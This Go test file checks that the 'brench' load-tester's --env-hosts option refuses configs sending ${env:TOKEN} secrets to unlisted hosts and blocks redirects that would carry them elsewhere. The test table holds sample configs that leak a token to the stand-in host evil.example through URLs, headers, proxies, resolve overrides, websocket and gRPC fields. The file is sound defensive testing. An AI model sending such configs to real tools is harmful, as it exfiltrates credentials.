package server

import (
	"bytes"
	"encoding/json"
	"net"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"sync/atomic"
	"testing"

	"github.com/samanx10/brench/internal/hostlist"
)

// --env-hosts: a config that would send a filled-in ${env:NAME} value to a
// host the operator did not list is refused with a 400 naming the host and
// the flag, before any variable is read, on every path --expand-env covers.
func TestEnvHostsRefusesUnlistedHosts(t *testing.T) {
	var reads atomic.Int32
	old := getenv
	getenv = func(k string) string { reads.Add(1); return "env-s3cret" }
	t.Cleanup(func() { getenv = old })
	s := newTestServer()
	expandOn(s, "TOKEN")

	run := func(extra string) string {
		return `{"method":"GET","workers":1,"durationSeconds":1,"slo":"p99<1s",` + extra + `}`
	}
	for _, tc := range []struct {
		name, path, body, want string
	}{
		{"url", "/api/tests", run(`"url":"http://evil.example/?k=${env:TOKEN}"`), "url goes to evil.example:80, which is not listed"},
		{"find", "/api/find", run(`"url":"https://evil.example/","headers":{"X-Token":"${env:TOKEN}"}`), "url goes to evil.example:443"},
		{"step", "/api/tests", run(`"scenario":{"mode":"sequence","steps":[{"method":"GET","url":"http://127.0.0.1:20900/","headers":{"X-Token":"${env:TOKEN}"}},{"method":"GET","url":"http://evil.example/{{.Prev.body}}"}]}`), "scenario.steps[1].url goes to evil.example:80"},
		{"template host", "/api/tests", run(`"url":"http://{{.Vars.h}}/","headers":{"X-Token":"${env:TOKEN}"}`), "builds its host from a template"},
		{"proxy", "/api/tests", run(`"url":"http://127.0.0.1:20900/","headers":{"X-Token":"${env:TOKEN}"},"connection":{"proxy":"http://evil.example:3128"}`), "connection.proxy goes to evil.example:3128"},
		{"resolve", "/api/tests", run(`"url":"http://api.example.com/","headers":{"X-Token":"${env:TOKEN}"},"connection":{"resolve":["api.example.com:80:198.51.100.9"]}`), "connection.resolve[0] goes to 198.51.100.9:80"},
		{"websocket", "/api/tests", run(`"protocol":"websocket","url":"ws://evil.example/s","websocket":{"message":"${env:TOKEN}"}`), "url goes to evil.example:80"},
		{"grpc", "/api/tests", run(`"protocol":"grpc","url":"evil.example:443","grpc":{"method":"a.B/C","data":"{\"t\":\"${env:TOKEN}\"}"}`), "url goes to evil.example:443"},
		{"grpc discovery", "/api/grpc/methods", `{"target":"evil.example:443","headers":{"authorization":"Bearer ${env:TOKEN}"}}`, "target goes to evil.example:443"},
	} {
		w := httptest.NewRecorder()
		s.Handler().ServeHTTP(w, httptest.NewRequest(http.MethodPost, tc.path, bytes.NewBufferString(tc.body)))
		out := w.Body.String()
		if w.Code != http.StatusBadRequest || !strings.Contains(out, tc.want) || !strings.Contains(out, "brench serve --env-hosts") {
			t.Errorf("%s: %d %s", tc.name, w.Code, out)
		}
		if strings.Contains(out, "env-s3cret") {
			t.Errorf("%s: the value is in the answer: %s", tc.name, out)
		}
	}
	if n := reads.Load(); n != 0 {
		t.Fatalf("refused configs read the environment %d times", n)
	}

	// a config without placeholders goes anywhere, as before
	w := httptest.NewRecorder()
	s.Handler().ServeHTTP(w, httptest.NewRequest(http.MethodPost, "/api/tests", bytes.NewBufferString(run(`"url":"http://evil.example/","timeoutSeconds":1`))))
	if w.Code == http.StatusBadRequest && strings.Contains(w.Body.String(), "env-hosts") {
		t.Fatalf("a config without placeholders was refused: %s", w.Body)
	}
	stopCurrent(s)
}

// A listed host answering with a redirect to an unlisted one does not get
// the filled header (or body) passed on: the redirect is refused and counted
// as an error. To a listed host it is followed. Targets: 127.0.0.1 redirects
// to a second listener on 127.0.0.2 (or localhost when 127.0.0.2 is not
// available).
func TestEnvHostsRedirects(t *testing.T) {
	withEnv(t, map[string]string{"TOKEN": "env-s3cret"})
	var mu sync.Mutex
	var leaked []string
	bLn, err := net.Listen("tcp", "127.0.0.2:0")
	bHost := "127.0.0.2"
	if err != nil {
		bLn, err = net.Listen("tcp", "[::1]:0")
		bHost = "::1"
		if err != nil {
			t.Skip("no second loopback address")
		}
	}
	b := &httptest.Server{Listener: bLn, Config: &http.Server{Handler: http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		leaked = append(leaked, r.Header.Get("X-Token"))
		mu.Unlock()
	})}}
	b.Start()
	defer b.Close()
	a := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		http.Redirect(w, r, b.URL+"/landed", http.StatusTemporaryRedirect)
	}))
	defer a.Close()
	_, bPort, _ := net.SplitHostPort(bLn.Addr().String())

	for _, tc := range []struct {
		hosts    string
		followed bool
	}{
		{"127.0.0.1", false},
		{"127.0.0.1," + hostlist.HostPort(bHost, bPort), true},
	} {
		leaked = nil
		s := newTestServer()
		expandOn(s, "TOKEN")
		s.config.EnvHosts = hostlist.MustParse(tc.hosts)
		body := `{"url":"` + a.URL + `/","method":"POST","body":"{\"t\":\"${env:TOKEN}\"}","headers":{"X-Token":"${env:TOKEN}"},"workers":1,"durationSeconds":1,"timeoutSeconds":1}`
		w := httptest.NewRecorder()
		s.Handler().ServeHTTP(w, httptest.NewRequest(http.MethodPost, "/api/tests", bytes.NewBufferString(body)))
		if w.Code != http.StatusCreated {
			t.Fatalf("%s: %d %s", tc.hosts, w.Code, w.Body)
		}
		var created struct{ ID string }
		_ = json.Unmarshal(w.Body.Bytes(), &created)
		s.mu.Lock()
		eng := s.engines[created.ID]
		s.mu.Unlock()
		eng.Wait()
		fr := eng.FinalResult()
		mu.Lock()
		got := append([]string(nil), leaked...)
		mu.Unlock()
		if tc.followed {
			if len(got) == 0 || got[0] != "env-s3cret" || fr.Metrics.FailedRequests != 0 {
				t.Fatalf("listed redirect: %d requests reached it (%v), errors %v", len(got), first(got), fr.Errors)
			}
			continue
		}
		if len(got) != 0 {
			t.Fatalf("an unlisted host got %d requests (X-Token %q)", len(got), first(got))
		}
		refused := false
		for msg := range fr.Errors {
			if strings.Contains(msg, "not in --env-hosts") && strings.Contains(msg, bHost) {
				refused = true
			}
		}
		if !refused || fr.Metrics.TotalRequests == 0 {
			t.Fatalf("errors %v", fr.Errors)
		}
	}
}

func first(s []string) string {
	if len(s) == 0 {
		return ""
	}
	return s[0]
}

func stopCurrent(s *Server) {
	s.mu.Lock()
	e := s.current
	s.mu.Unlock()
	if e != nil {
		e.Stop()
		e.Wait()
	}
}
